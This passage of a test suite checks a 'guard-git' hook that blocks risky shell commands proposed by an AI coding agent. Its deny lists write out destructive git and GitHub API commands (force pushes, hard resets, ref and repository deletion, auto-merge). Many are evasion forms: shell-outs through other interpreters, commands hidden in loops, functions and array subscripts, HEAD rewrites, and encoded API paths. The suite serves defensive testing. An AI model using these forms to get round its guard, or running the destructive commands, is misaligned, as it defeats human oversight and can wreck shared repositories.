    "git branch -u origin/main && git push",
    "git branch --set-upstream-to=origin/main && git push",
    "git branch --set-upstream-to origin/main; git push",
    "git config branch.claude/feature.merge refs/heads/main && git push",
    "git checkout -b claude/y origin/main && git push",
    "at now <<< 'git push --force origin x'",
    "echo 'git push --force origin x' | at now",
    "node -e \"console.log('git reset --hard'); require('child_process').execSync('git status')\"",
    "ruby -e '%x(git push --force origin x)'",
    // programs that can reach a shell without a listed shell-out call keep their text scanned
    "python3 -c \"from os import system as s; s('git push --force origin x')\"",
    "node -e \"module.constructor._load('child_process').execSync('git push --force origin x')\"",
    "osascript -e 'tell application \"Terminal\" to do script \"git push --force origin x\"'",
  ])("denies %s", (command) => {
    const reason = hookDecision(command);
    expect(reason).toMatch(/^NEXORA-OP-1 §3: /);
    expect(reason).not.toMatch(/too deeply/);
  });

  it.each([
    "python3 -I -c 'print(1)'",
    "python3 -Ic 'print(1)'",
    "git -c alias.a=b -c alias.b=a a",
    "git -c alias.st=status st",
    "git -c alias.p=push p -u origin claude/x",
    "git -c alias.p='!git push' p -u origin claude/x",
    "git clean -nd",
    "git clean -d",
    "git -c clean.requireForce=false clean -n",
    'X=(git status); echo "${X[@]}"',
    "git-lfs ls-files",
    "git branch -u origin/claude/feature && git push",
    "git config push.default current && git push",
    "git branch -u origin/main && git push -u origin claude/feature",
    "at -l",
    // literal text that is only printed or matched: no shell-out primitive in the program
    "node -e \"console.log('Never run git push --force')\"",
    "python3 -c \"print('git push --force is prohibited by policy')\"",
    "awk '/git push -f / {n++} END {print n+0}' docs/quality/GUARD-RAILS.md",
  ])("allows %s (must not regress)", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("GF-0029 guard-git: `cd -` goes to the previous directory, not HOME", () => {
  let root = "";
  let feature = "";
  let mainRepo = "";
  beforeAll(() => {
    root = mkdtempSync(join(tmpdir(), "nexora-guard-cd-dash-"));
    feature = join(root, "feature");
    mainRepo = join(root, "main-checkout");
    initRepo(feature, "claude/feature");
    initRepo(mainRepo, "main");
  });
  afterAll(() => rmSync(root, { recursive: true, force: true }));
  const fill = (command: string) => command.replaceAll("{FEATURE}", feature);

  /** Like decide(), with HOME pointing at the feature-branch repository (so plain `cd` reaches it). */
  function decideWithHome(command: string, cwd: string): string | null {
    const input = JSON.stringify({ tool_name: "Bash", tool_input: { command }, cwd });
    const result = spawnSync(process.execPath, [HOOK], { input, encoding: "utf8", env: { ...process.env, HOME: feature } });
    expect(result.status).toBe(0);
    if (!result.stdout.trim()) return null;
    const out = JSON.parse(result.stdout) as { hookSpecificOutput: { permissionDecision: string; permissionDecisionReason: string } };
    expect(out.hookSpecificOutput.permissionDecision).toBe("deny");
    return out.hookSpecificOutput.permissionDecisionReason;
  }

  it.each(["cd - && git push origin HEAD", "cd - && git push", "cd -- - && git push", "cd -L - && git push origin HEAD", "pushd - && git push"])(
    "fails closed for %s from a session on main even when HOME is a feature-branch repository",
    (command) => {
      expect(decideWithHome(command, mainRepo)).toMatch(/cannot determine the branch/);
    },
  );

  it.each(["cd && git push origin HEAD", "cd -P && git push", "cd -L {FEATURE} && git push origin HEAD", "cd -- {FEATURE} && git push"])(
    "allows %s from a session on main (options and plain cd still resolve)",
    (command) => {
      expect(decideWithHome(fill(command), mainRepo)).toBeNull();
    },
  );
});

describe("GF-0030 guard-git: `>&file` redirections are recorded as writes", () => {
  it.each([
    ["echo 'ref: refs/heads/main' >& .git/HEAD; git push", /cannot determine the branch/],
    ["echo 'ref: refs/heads/main' >&.git/HEAD && git push origin HEAD", /cannot determine the branch/],
    ["echo 'git push --force origin x' >& s.sh; bash s.sh", /written earlier in the same command line/],
    ["printf 'git reset --hard' >&run.sh && sh ./run.sh", /written earlier in the same command line/],
    ["echo 'git push --force origin x' 1>& s.sh; bash s.sh", /written earlier in the same command line/],
  ])("denies %s", (command, reason) => {
    expect(hookDecision(command)).toMatch(reason);
  });

  it.each([
    "npm test 2>&1 | tail -n 5; git push",
    "echo hi >&2; git push",
    "echo hi 1>&2 && git push origin HEAD",
    "exec 3>&1; echo x >&3-; git status",
    "echo x >&-; git push",
    "npm run build >/tmp/build.log 2>&1 && git push",
  ])("allows %s (descriptor duplication is not a write)", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("GF-0030 guard-git: subshell redirections are recorded as writes", () => {
  it.each([
    ["(echo 'ref: refs/heads/main') > .git/HEAD; git push", /cannot determine the branch/],
    ["(echo 'ref: refs/heads/main') >& .git/HEAD; git push", /cannot determine the branch/],
    ["(echo 'git push --force origin x') > s.sh; bash s.sh", /written earlier in the same command line/],
    ["(echo 'git push --force origin x') >& s.sh && sh ./s.sh", /written earlier in the same command line/],
  ])("denies %s", (command, reason) => {
    expect(hookDecision(command)).toMatch(reason);
  });

  it.each(["(npm test) > /tmp/test.log 2>&1; git push", "(cd src && npm test) 2>&1 | tail -n 5; git push origin HEAD"])(
    "allows %s (a subshell writing an ordinary file)",
    (command) => {
      expect(hookDecision(command)).toBeNull();
    },
  );
});

describe("GF-0030 guard-git: writes to run-time targets fail closed for scripts run later", () => {
  it.each([
    "echo 'git push --force origin x' > $X; bash s.sh",
    "echo 'git push --force origin x' &> $X; bash s.sh",
    "echo 'git push --force origin x' >& $X; bash s.sh",
    'echo \'git push --force origin x\' > "$D/s.sh"; bash /abs/s.sh',
    "cd $D; echo 'git push --force origin x' > s.sh; bash /abs/s.sh",
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/written earlier in the same command line/);
  });

  it.each(['npm test > "$LOG_DIR/build.log" 2>&1; ./scripts/check.sh', 'echo "$X" > notes.txt; ./scripts/check.sh'])(
    "allows %s (the written file cannot be the script)",
    (command) => {
      expect(hookDecision(command)).toBeNull();
    },
  );
});

describe("GF-0030 guard-git: HEAD writes are found through unnormalised and run-time paths", () => {
  it.each([
    "echo 'ref: refs/heads/main' > .git//HEAD; git push",
    "echo 'ref: refs/heads/main' >& .git/./HEAD; git push",
    'echo \'ref: refs/heads/main\' > "$(git rev-parse --git-dir)/HEAD"; git push',
    'echo \'ref: refs/heads/main\' >& "$(git rev-parse --git-dir)/HEAD"; git push',
    "echo 'ref: refs/heads/main' > $X; git push",
    "cp x .git//HEAD; git push",
    'cp x "$(git rev-parse --git-dir)/HEAD"; git push',
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/cannot determine the branch/);
  });

  it.each(['npm test > "$LOG_DIR/build.log" 2>&1; git push', "echo hi > .git/HEAD.bak; git push", 'cat "$(git rev-parse --git-dir)/config"; git push'])(
    "allows %s (the path cannot be a HEAD file)",
    (command) => {
      expect(hookDecision(command)).toBeNull();
    },
  );
});


describe("guard-git: compound commands are parsed and their commands checked like top-level ones", () => {
  it.each([
    // case: the word, every pattern and every arm (;; ;& ;;&)
    "case x in x) git push --force origin x;; esac",
    "case $(git reset --hard) in x) echo;; esac",
    "case x in $(git push --force origin x)) echo;; esac",
    "case x in a) echo;; b|$(git clean -fd)) echo;; esac",
    "case x in (a) echo ;& (b) git branch -D x ;;& *) : ;; esac",
    "case x in\n  a) echo a ;;\n  *) git reset --hard\nesac",
    'echo "$(case x in a) git push --force origin x;; esac)"',
    // loops: word lists, conditions and bodies
    "for b in $(git push --force origin x); do echo $b; done",
    "for b in a; do git push --force origin x; done",
    "for b in a b\ndo\n  git push --delete origin $b\ndone",
    "for ((i=0; i<3; i++)); do git push --force origin x; done",
    "for ((i=$(git reset --hard); i<3; i++)); do :; done",
    "while git push --force origin x; do :; done",
    "until false; do git reset --hard; done",
    "select x in a b; do git push --force origin x; done",
    "for b in --force; do git push origin $b; done",
    "for b in $(git branch --format='%(refname:short)'); do git push origin \"$b\"; done",
    // if / elif / else: conditions and every branch
    "if git push --force origin x; then :; fi",
    "if true; then :; elif git clean -fd; then :; fi",
    "if true; then :; else git branch -D y; fi",
    "if [ -n \"$(git push --force origin x)\" ]; then :; fi",
    // { …; }, [[ … ]], (( … )), !, time, function
    "{ git push --force origin x; }",
    "[[ $(git push --force origin x) == y ]] && echo",
    "[[ -f x ]] && git push --force origin x",
    "(( $(git reset --hard) ))",
    "((git push --force origin x))",
    "! git push --force origin x",
    "time { git push --force origin x; }",
    "function f { git push --force origin x; }",
    "function git push --force origin x",
    // reserved words used as plain arguments are not structure
    "echo for while do done if then fi case esac; git push --force origin x",
    "echo done; git push --force origin x",
    "git commit -m fi && git push --force origin x",
    // the standard input of a compound command reaches the commands inside it
    "echo 'git push --force origin x' | while read l; do bash; done",
    "while read l; do bash; done <<'EOF'\ngit push --force origin x\nEOF",
    "{ bash; } <<< 'git push --force origin x'",
    "echo 'git push --force origin x' | (bash)",
    "echo 'git push --force origin x' | bash -c bash",
    "while read l; do echo \"$l\"; done < <(git push --force origin x)",
    // text the parser still cannot read fails closed
    "for x in a & git push --force origin x; do :; done",
    "[[ x ]] git push --force origin x",
    "X=1 { git push --force origin x; }",
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each([
    // the CI poll loop that used to be denied as unparseable shell text
    "for i in $(seq 1 40); do s=$(gh api \"repos/o/r/commits/abc/check-runs\" --jq '.x'); case \"$s\" in *pending*|\"\") sleep 20;; *) echo \"verify=$s\"; break;; esac; done",
    "if gh api repos/o/r/pulls/1 --jq .state | grep -q open; then echo open; fi",
    'while read -r f; do echo "$f"; done < list.txt',
    'for f in *.md; do wc -l "$f"; done',
    'case "$(git branch --show-current)" in main) echo on-main;; claude/*) echo feature;; *) echo other;; esac',
    "case x in x) git push origin claude/x;; esac",
    "for x in a b\ndo\n  echo $x\ndone",
    "case x in\n  a) echo a ;;\n  *) echo b\nesac",
    "if true\nthen\n  echo\nelif false; then echo; else echo; fi && git push",
    "until [ -f done.txt ]; do sleep 5; done",
    "while :; do sleep 1; done & git status",
    'for f in $(git ls-files \'*.ts\'); do npx eslint "$f" || exit 1; done',
    "while read l; do echo \"$l\"; done < <(git log --oneline)",
    "[[ a < b && c ]] && git status",
    "[[ $x =~ ^(a|b)$ ]] && echo yes",
    "(( n = 1 + 2 )) && echo $n",
    'for b in "$(git branch --show-current)"; do git push origin "$b"; done',
    'B=$(git branch --show-current); for i in 1 2; do git push origin "$B"; done',
    'for i in 1 2; do B=$(git branch --show-current); git push origin "$B"; done',
    "for b in claude/a claude/b; do git push origin $b; done",
    "echo if then fi; git commit -m done",
    "if true; then cat <<EOF\nfi\nEOF\nfi",
    "time git status",
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: branch and directory changes inside compound commands (GF-0021)", () => {
  let root = "";
  let feature = "";
  let mainRepo = "";
  beforeAll(() => {
    root = mkdtempSync(join(tmpdir(), "nexora-guard-compound-"));
    feature = join(root, "feature");
    mainRepo = join(root, "main-checkout");
    initRepo(feature, "claude/feature");
    initRepo(mainRepo, "main");
    mkdirSync(join(root, "empty"));
  });
  afterAll(() => rmSync(root, { recursive: true, force: true }));
  const fill = (command: string) => command.replaceAll("{ROOT}", root).replaceAll("{FEATURE}", feature).replaceAll("{MAIN}", mainRepo);

  it.each([
    "if [ -f x ]; then git checkout main; fi; git push",
    "if [ -f x ]; then :; else cd {MAIN}; fi && git push",
    'case "$x" in a) git checkout main;; esac; git push origin HEAD',
    "for b in claude/a main; do git checkout $b && git push; done",
    // a later iteration runs after an earlier one switched
    "for i in 1 2; do git push; git checkout main; done",
    "while true; do git push; git checkout main; done",
    // git worktree add: the new work tree has that branch checked out
    "git worktree add {ROOT}/wt main && git -C {ROOT}/wt push",
    "git worktree add {ROOT}/empty main && git -C {ROOT}/empty push",
    "git worktree add {ROOT}/main && git push",
  ])("denies %s from a feature-branch session", (command) => {
    expect(decide(fill(command), feature)).toMatch(/main is checked out|cannot determine the branch|can push to main/);
  });

  it.each([
    // a value that needs several iterations to reach main (A=$B; B=main) is still seen: loops run to a fixed point
    "D=.; E=.; for i in 1 2 3; do case $i in *) cd $D;; esac; git push; D=$E; E={MAIN}; done",
    "D=.; E=.; while true; do cd $D; git push; D=$E; E={MAIN}; done",
    "A=claude/x; B=claude/x; for i in 1 2 3; do git checkout $A; git push; A=$B; B=main; done",
    // function bodies are checked again where they are called
    "f() { git push; }; git checkout main && f",
    "function f { git push; }; git checkout main && f",
    "for i in 1; do function f { git push; }; done; git checkout main && f",
    "f() { git push; }; for b in main; do git checkout $b; done; f",
    "f() { git push; }; cd {MAIN} && f",
    "if [ -f x ]; then f() { echo hi; }; else f() { git push; }; fi; git checkout main; f",
    "for i in 1 2; do f; f() { git push; }; git checkout main; done",
    // the loop (or function) can end at a break, continue or return, after which nothing else in the body runs
    "while true; do git checkout main && break && git checkout claude/f; done; git push",
    "for i in 1 2; do git checkout main && continue && git checkout claude/f; done; git push",
    "f() { git checkout main && return && git checkout claude/f; }; f; git push",
  ])("denies %s from a feature-branch session (verifier round 2)", (command) => {
    expect(decide(fill(command), feature)).toMatch(/main is checked out|cannot determine the branch|can push to main/);
  });

  it.each([
    // a loop whose body leaves the directory with cd .. still widens it (a failed cd keeps the old one)
    "for d in src tests; do cd $d; ls; cd ..; done; git push",
  ])("fails closed for %s (documented false positive)", (command) => {
    expect(decide(fill(command), feature)).toMatch(/cannot determine the branch/);
  });

  it.each([
    "f() { echo hi; }; f; f; git push",
    "f() { git push; }; f; git checkout claude/x && f",
    "for i in 1 2; do B=$(git branch --show-current); git push origin \"$B\"; done",
    "for i in 1 2; do B=claude/y; git push origin \"$B\"; B=main; done",
    // the branches a loop switches to are followed as a set: none of them is main
    "for b in claude/a claude/b; do git checkout $b && npm test; done; git push",
  ])("allows %s from a feature-branch session (verifier round 2)", (command) => {
    expect(decide(fill(command), feature)).toBeNull();
  });

  it.each([
    "for d in {FEATURE} {MAIN}; do cd $d; done; git push",
    "while [ -f x ]; do cd ..; done; git push",
    'git worktree "$X" {ROOT}/wt main && git push',
    'git worktree add {ROOT}/wt "$B" && git push',
  ])("fails closed for %s (the branch or directory after the loop is not known)", (command) => {
    expect(decide(fill(command), feature)).toMatch(/cannot determine the branch|main is checked out/);
  });

  it.each([
    "if [ -f x ]; then git checkout -b claude/y; fi; git push",
    "if [ -f x ]; then cd {FEATURE}; fi && git push",
    "for d in a b; do echo $d; done; git push",
    "for f in *.md; do wc -l \"$f\"; done && git push -u origin HEAD",
    "git worktree add {ROOT}/wt claude/x && git push",
    "git worktree list && git push",
    "for d in {FEATURE} {MAIN}; do (cd $d && git status); done; git push",
  ])("allows %s from a feature-branch session", (command) => {
    expect(decide(fill(command), feature)).toBeNull();
  });
});

describe("guard-git: loop fixed point, array subscripts, function calls (verifier round 2)", () => {
  it.each([
    // values that reach a dangerous form only on the third iteration or later
    "A=x; B=x; for i in 1 2 3; do case $i in *) git push origin $A;; esac; A=$B; B=main; done",
    "A=x; B=x; for ((i=0;i<3;i++)); do git push origin $A; A=$B; B=main; done",
    "A=x; B=x; for i in 1 2 3; do git push origin $A; A=$B; B=main; done",
    "A=x; B=x; while true; do git push origin $A; A=$B; B=main; done",
    "A=x; B=x; until false; do git push origin $A; A=$B; B=main; done",
    "A=echo; B=echo; for i in 1 2 3; do case 1 in 1) $A git push --force origin x;; esac; A=$B; B=; done",
    "A=s.txt; B=s.txt; for i in 1 2 3; do case 1 in 1) bash $A;; esac; echo 'git push -f origin x' > s.sh; A=$B; B=s.sh; done",
    "A='gh pr view'; B='gh pr view'; for i in 1 2 3; do case 1 in 1) eval \"$A 1\";; esac; A=$B; B='gh pr merge'; done",
    "A=x; B=x; C=x; for i in 1 2 3 4; do git push origin $A; A=$B; B=$C; C=main; done",
    "for i in 1 2; do for j in 1 2; do git push origin $A; A=$B; B=main; done; done",
    // a conditional assignment does not replace a value an earlier iteration left
    "B=claude/x; for i in 1 2; do [ -f x ] && B=$(git branch --show-current); git push origin \"$B\"; B=main; done",
    "B=claude/x; for i in 1 2; do [ -f x ] && { B=claude/y; }; git push origin \"$B\"; B=main; done",
    // push configuration written in one iteration
    "for i in 1 2; do git push; git config push.default upstream; done",
    // code in array subscripts, run by arithmetic evaluation
    "x='a[$(git push --force origin claude/x)]'; (( x ))",
    "x='a[$(git push --force origin claude/x)]'; [[ x -eq 0 ]]",
    "x='a[$(git push --force origin claude/x)]'; [[ $x -gt 1 ]]",
    "x='a[$(git push --force origin claude/x)]'; for ((i=0;i<x;i++)); do :; done",
    "x='a[$(git push --force origin claude/x)]'; echo $((x))",
    "x='a[$(git push --force origin claude/x)]'; echo $(( $x + 1 ))",
    "x='a[$(git push --force origin claude/x)]'; let x",
    "x='a[$(git push --force origin claude/x)]'; case 1 in 1) (( x ));; esac",
    "x='a[$(git push --force origin claude/x)]'; while (( x )); do :; done",
    "x='a[$(git push --force origin claude/x)]'; if (( x > 1 )); then :; fi",
    "x='a[`git push --force origin claude/x`]'; (( x ))",
    "y='a[$(git push --force origin claude/x)]'; x=y; (( x ))",
    "x='a[$(git push --force origin claude/x)]'; echo ${b[x]}",
    "[[ -v 'a[$(git push --force origin claude/x)]' ]]",
    "[ -v 'a[$(git push --force origin claude/x)]' ]",
    "test -v 'a[$(git push --force origin claude/x)]'",
    "unset 'a[$(git push --force origin claude/x)]'",
    "printf -v 'a[$(git push --force origin claude/x)]' x",
    "read 'a[$(git push --force origin claude/x)]' <<< x",
    "declare 'a[$(git push --force origin claude/x)]=1'",
    "if [[ -v 'a[$(git push --force origin claude/x)]' ]]; then :; fi",
    "for i in 1; do [[ -v 'a[$(git push --force origin claude/x)]' ]]; done",
    "case 1 in 1) [[ -v 'a[$(git push --force origin claude/x)]' ]];; esac",
    "x='b[$(git push --force origin claude/x)]'; a[x]=1",
    // function calls: recursion, standard input of the call
    "f() { git status; f; }; f",
    "f() { bash; }; echo 'git push --force origin x' | f",
    "f() { git push --force origin x; }; f",
    // gh api: scheme in any case, . and .. segments
    "gh api -X DELETE HTTPS://api.github.com/repos/o/r/git/refs/heads/main",
    "gh api -X DELETE Https://api.github.com/repos/o/r/rulesets/1",
    "gh api -X POST HTTPS://api.github.com/repos/o/r/merges -f base=main -f head=x",
    "gh api HTTP://api.github.com/graphql -f query='mutation{mergePullRequest(input:{}){x}}'",
    "gh api HTTPS://API.GITHUB.COM/graphql -f query='mutation{mergePullRequest(input:{}){x}}'",
    "for s in HTTPS; do gh api -X DELETE $s://api.github.com/repos/o/r/rulesets/1; done",
    "gh api -X DELETE repos/o/r/./rulesets/1",
    "gh api -X PUT repos/o/r/pulls/1/./merge",
    "gh api -X PUT repos/o/r/pulls/1/x/../merge",
    "gh api -X PUT repos/o/r/pulls/1/x/%2E%2E/merge",
    "gh api -X PATCH repos/o/r/pulls/1/merge/..",
    "gh api ./graphql -f query='mutation{mergePullRequest(input:{}){x}}'",
    "gh api x/../graphql -f query='mutation{mergePullRequest(input:{}){x}}'",
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each([
    "for i in 1 2 3; do echo $i; done",
    "A=1; for i in 1 2 3; do A=$((A+1)); done; echo $A",
    "n=0; while [ $n -lt 3 ]; do n=$((n+1)); git status; done",
    "for i in 1 2; do B=claude/y; git push origin \"$B\"; done",
    "x=5; (( x > 1 )) && echo big",
    "a=(1 2 3); echo ${a[1]} $((a[0] + 1))",
    "for ((i=0;i<3;i++)); do echo $i; done",
    "[[ -v HOME ]] && echo set",
    "declare -a list=(a b); unset 'list[0]'",
    "printf -v out '%s' x; read -r line <<< x",
    "let 'n=1+2'",
    "f() { echo hi; }; f; f",
    "f() { git status; }; f && git push origin claude/x",
    "gh api HTTPS://api.github.com/repos/o/r/pulls/1",
    "gh api -X POST HTTPS://api.github.com/repos/o/r/issues/1/comments -f body=x",
    "gh api HTTPS://api.github.com/graphql -f query='query { viewer { login } }'",
    "gh api repos/o/r/contents/docs/../README.md",
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: gh api endpoint spellings and gh repo sync", () => {
  it.each([
    "gh api /graphql -f query='mutation { mergePullRequest(input:{pullRequestId:\"P\"}) { clientMutationId } }'",
    "gh api https://api.github.com/graphql -f query='mutation { deleteRef(input:{refId:\"x\"}) { clientMutationId } }'",
    "gh api 'graphql?x=1' -f query='mutation { mergeBranch(input:{}) { clientMutationId } }'",
    "gh api //graphql/ -f query='mutation { updateRefs(input:{}) { clientMutationId } }'",
    "gh api api/graphql -f query='mutation { deleteRepository(input:{}) { clientMutationId } }'",
    "gh api %67raphql -f query='mutation { mergePullRequest(input:{}) { clientMutationId } }'",
    "gh api 'graphql?query=mutation%7BmergePullRequest(input:%7B%7D)%7Bx%7D%7D' -X POST",
    "gh api /graphql -F query=@m.graphql",
    "gh api https://api.github.com/graphql --input body.json",
    // percent-escapes decoded until stable, however deeply nested
    "gh api -X PUT repos/o/r/pulls/1/%25252525252525256Derge",
    "gh api -X PATCH repos/o/r/git/refs/heads%2Fmain -f sha=abc",
    "gh api -X DELETE repos/o/r/git/refs/heads/%2563laude%252Fx",
    // malformed escapes in a write fail closed
    "gh api -X PUT repos/o/r/pulls/1/%6",
    "gh api -X PUT 'repos/o/r/pulls/1/%zz'",
    // gh repo sync --force hard-resets a branch
    "gh repo sync --force",
    "gh repo sync o/r --force",
    "gh repo sync o/r --force=true",
    'gh repo sync "$X"',
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each([
    "gh api /graphql -f query='query { viewer { login } }'",
    "gh api https://api.github.com/graphql -f query='mutation { resolveReviewThread(input:{threadId:\"x\"}) { thread { id } } }'",
    "gh api 'repos/o/r/pulls/1/%zz'",
    "gh api -X POST repos/o/r/issues/1/comments -f body='100% sure'",
    "gh api -X POST 'repos/o/r/issues/1/comments?x=%41' -f body=x",
    "gh repo sync",
    "gh repo sync o/r -b claude/x",
    "gh repo sync o/r --force=false",
    "gh repo view o/r",
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

// Auto-merge enabled on a PR merges it as soon as the required check passes, without the gate (NEXORA-OP-1 §2.5).
describe("guard-git: the auto-merge REST route (NX-AUD-087)", () => {
  it.each([
    "gh api -X PUT repos/o/r/pulls/5/ccr/auto_merge",
    "gh api -X POST repos/o/r/pulls/5/ccr/auto_merge",
    "gh api --method PUT repos/o/r/pulls/5/ccr/auto_merge",
    "gh api --method=PUT repos/o/r/pulls/5/ccr/auto_merge -f merge_method=merge",
    "gh api -XPUT /repos/o/r/pulls/5/ccr/auto_merge",
    "gh api -iX PUT https://api.github.com/repos/o/r/pulls/5/ccr/auto_merge/",
    "gh api -X PUT 'repos/o/r/pulls/5/ccr/auto_merge?x=1'",
    "gh api -X PUT repos/o/r/pulls/5/ccr/%61uto%5Fmerge",
    "gh api -X PUT repos/o/r/pulls/5%2Fccr%252Fauto_merge",
    "gh api -X PUT repos/o/r/pulls/5//CCR/AUTO_MERGE",
    "gh api repos/o/r/pulls/5/ccr/auto_merge --input body.json",
    "gh api repos/o/r/pulls/5/ccr/auto_merge -f merge_method=squash",
    "gh api -X PUT repos/o/r/pulls/5/auto_merge",
    'gh api -X PUT "repos/o/r/pulls/$N/ccr/auto_merge"',
    'gh api -X "$M" repos/o/r/pulls/5/ccr/auto_merge',
    'gh api -X PUT "repos/o/r/pulls/5/ccr/$X"',
    'gh api -X PUT "repos/o/r/pulls/5/$X/auto_merge"',
    "bash -c 'gh api -X PUT repos/o/r/pulls/5/ccr/auto_merge'",
    // GitHub's numeric spelling of the repository.
    "gh api -X PUT repositories/123/pulls/5/ccr/auto_merge",
    "gh api -X PUT https://api.github.com/repositories/123/pulls/5/ccr/auto_merge",
    "gh api -X PUT repositories/123/pulls/5/ccr/%61uto_merge",
    "gh api -X PUT repositories/123/pulls/5/merge",
    'gh api -X PUT "repositories/$ID/pulls/5/ccr/auto_merge"',
    'gh api -X PUT "repositories/123/pulls/$N/ccr/auto_merge"',
    "bash -c 'gh api -X PUT repositories/123/pulls/5/ccr/auto_merge'",
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: .*npm run merge-pr/);
  });

  // A run-time part that can hold the rest of the route can hold other prohibited ones too, whose reason comes first.
  it.each([
    'gh api -X PUT "repos/o/r/$X"',
    'gh api -X PUT "repos/o/r/$X/ccr/auto_merge"',
    'gh api -X PUT "repositories/123/$X"',
    // A variable after pulls/ or in place of the repository can hold 5/merge or 123/pulls/5/merge (GF-0104).
    'gh api -X PUT "repos/o/r/pulls/$X"',
    'gh api -X PUT "repos/o/r/pulls/$X/"',
    'gh api -X PUT "repos/o/r/pulls/$X" -f merge_method=squash',
    'gh api -X "$M" "repos/o/r/pulls/$X"',
    'gh api -X PUT "repositories/123/pulls/$X"',
    'gh api -X PUT "repositories/$R"',
    'gh api -X PUT "repos/o/$R"',
    // Two variables side by side are one unknown part.
    'gh api -X PUT "repos/o/r/pulls/$A$B"',
    'gh api -X PUT "repos/o/r/pulls/$N$(printf /merge)"',
    'gh api -X PUT "repositories/123/pulls/$A$B/"',
    'gh api -X PUT "repos/o/$R$S"',
    'gh api -X PUT "repositories/$R$S"',
    'gh api -X PUT "repos/$R$S"',
    // A variable over the repository and part of the route, with the ending written out.
    'gh api -X PUT "repos/o/$R/merge"',
    'gh api -X PUT "repositories/$R/merge"',
    'gh api -X PUT "repos/o/$R/5/merge"',
    'gh api -X PUT "repositories/$R/5/merge"',
    'gh api -X PUT "repos/o/$R/ccr/auto_merge"',
    'gh api -X PUT "repositories/$R/5/ccr/auto_merge"',
  ])("denies %s, whatever the reason given", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each([
    "gh api -X DELETE repositories/123",
    "gh api -X DELETE repositories/123/git/refs/heads/x",
    "gh api -X PATCH repositories/123/git/refs/heads/main -f sha=abc",
    "gh api -X PUT repositories/123/branches/main/protection --input body.json",
    "gh api -X DELETE repositories/123/rulesets/1",
  ])("denies %s, as with the repository's name", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each([
    "gh api repos/o/r/pulls/5",
    "gh api repos/o/r/pulls/5 --jq .auto_merge",
    'gh api -X PATCH "repositories/123/pulls/$N" -f body=x',
    'gh api -X POST "repos/o/$REPO/issues" -f title=x',
    'gh api -X POST "repos/o/$REPO/pulls" -F body=@body.md',
    'gh api -X POST "repositories/$ID/issues/5/comments" -f body=x',
    'gh api -X PUT "repos/o/$REPO/contents/a.md" -f message=x -f content=eA==',
    // An edit of the repository's settings, not a merge.
    'gh api -X PATCH "repos/o/$REPO" -f description=x',
    'gh api -X PATCH "repos/{owner}/$REPO" -F has_wiki=false',
    'gh api -X PATCH "repositories/$ID" -f description=x',
    "gh api repos/o/r/pulls/5/ccr/auto_merge",
    "gh api repos/o/r/pulls/5/ccr/review_threads",
    'gh api "repos/o/r/pulls/$N/ccr/review_threads"',
    "gh api -X PUT repos/o/r/pulls/5/ccr/review_threads/PRRT_x/resolve",
    'gh api -X PUT "repos/o/r/pulls/5/ccr/review_threads/$ID/resolve"',
    'gh api -X POST "repos/o/r/pulls/$N/ccr/review_threads/$ID"',
    "gh api -X PATCH repos/o/r/pulls/5 -f body='auto_merge stays off'",
    'gh api -X PATCH "repos/o/r/pulls/$N" -f body=x',
    'gh api "repos/o/r/issues/$N/comments" -f body=\'never ccr/auto_merge\'',
    "gh api repos/o/r/pulls/5/comments -f body=x",
    'gh api "repos/o/r/pulls/$N/comments/$ID/replies" -f body=x',
    "gh api -X PATCH repos/o/r/pulls/comments/7 -f body=x",
    "gh api repos/o/r/pulls/5/reviews -f event=COMMENT -f body=x",
    'gh api -X PUT "repos/o/r/pulls/5/reviews/$ID/dismissals" -f message=x',
    "gh api repos/o/r/pulls/5/requested_reviewers -f 'reviewers[]=x'",
    "gh api -X PUT repos/o/r/contents/docs/auto_merge -f message=x -f content=eA==",
    "gh api repos/o/r/git/refs -f ref=refs/heads/claude/auto_merge -f sha=abc",
    "gh api -X POST repos/o/r/labels -f name=auto_merge",
    "gh api repositories/123",
    "gh api repositories/123/pulls/5/ccr/auto_merge",
    "gh api repositories/123/issues/5/comments -f body=x",
    'gh api "repositories/$ID/issues/5/comments" -f body=x',
    "gh api -X PATCH repositories/123/pulls/5 -f body=x",
    "gh api repos/o/r/issues/1/comments -f body='see pulls/5/ccr/auto_merge'",
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

/**
 * Runs the hook like hookDecision() (temp repo on `branch`, optional subdirectories a/ and b/), with a
 * hard timeout so a regression fails instead of hanging; returns the deny reason (or null) and the time.
 */
function timedDecision(
  command: string,
  { branch = "claude/feature", env = {}, timeout = 15000 }: { branch?: string; env?: Record<string, string>; timeout?: number } = {},
): { reason: string | null; ms: number } {
  const repo = mkdtempSync(join(tmpdir(), "nexora-guard-timed-"));
  try {
    spawnSync("git", ["init", "-q", "-b", branch, repo]);
    mkdirSync(join(repo, "a"));
    mkdirSync(join(repo, "b"));
    const input = JSON.stringify({ tool_name: "Bash", tool_input: { command }, cwd: repo });
    const start = Date.now();
    const result = spawnSync(process.execPath, [HOOK], { input, encoding: "utf8", timeout, env: { ...process.env, ...env } });
    const ms = Date.now() - start;
    expect(result.error).toBeUndefined();
    expect(result.status).toBe(0);
    if (!result.stdout.trim()) return { reason: null, ms };
    const out = JSON.parse(result.stdout) as { hookSpecificOutput: { permissionDecision: string; permissionDecisionReason: string } };
    expect(out.hookSpecificOutput.permissionDecision).toBe("deny");
    return { reason: out.hookSpecificOutput.permissionDecisionReason, ms };
  } finally {
    rmSync(repo, { recursive: true, force: true });
  }
}

describe("guard-git: loop analysis is bounded and the hook always decides in time (verifier round 3, finding 0)", () => {
  it.each([
